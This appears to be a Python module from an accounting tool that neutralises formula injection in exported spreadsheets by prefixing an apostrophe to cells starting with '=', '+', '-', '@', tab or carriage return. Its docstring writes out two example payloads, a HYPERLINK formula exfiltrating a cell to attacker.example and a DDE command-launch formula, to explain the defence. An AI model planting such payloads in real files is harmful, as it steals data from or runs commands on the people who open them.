"""Making untrusted text safe to put in a spreadsheet.

Excel, LibreOffice and Google Sheets all treat a cell beginning with `=`, `+`, `-` or `@`
as a formula. That is a problem here for a specific and unusually likely reason: almost
every string in the generated workbook and the audit export originates outside the firm —
a transaction description from a client's bank statement, an account name the model
produced from that statement, a filename the client chose. And the people opening these
files are accountants, who open everything in Excel.

`=HYPERLINK("https://attacker.example?d="&A1,"Click")` in a description column becomes a
live link exfiltrating the neighbouring cell. `=cmd|'/c calc'!A0` is the DDE variant, which
older Excel will offer to run. Neither needs the client to do anything clever — a bank
statement with a crafted payee reference is enough.

The fix is to prefix an apostrophe, which Excel strips on display and treats as "this is
text". The cell reads identically to a human and is inert. It is applied at the boundary,
in the two places that write files, rather than at input, because the value must stay
unmodified in the database — a description is data, and mangling it on the way in would
corrupt the record the audit trail depends on.
"""

from __future__ import annotations

# The four Excel treats as formula starts, plus tab and carriage return, which can be used
# to shift the effective first character past a naive check.
_DANGEROUS_PREFIXES = ("=", "+", "-", "@", "\t", "\r")


def spreadsheet_safe(value: object) -> object:
    """Return `value` neutralised for a spreadsheet cell.

    Non-strings pass through untouched: a number must stay a number or the accountant
    cannot sum the column, and a number cannot carry a formula.
    """
    if not isinstance(value, str) or not value:
        return value
    if value.startswith(_DANGEROUS_PREFIXES):
        # A leading apostrophe is Excel's own "treat as text" marker. It is not displayed.
        return f"'{value}"
    return value
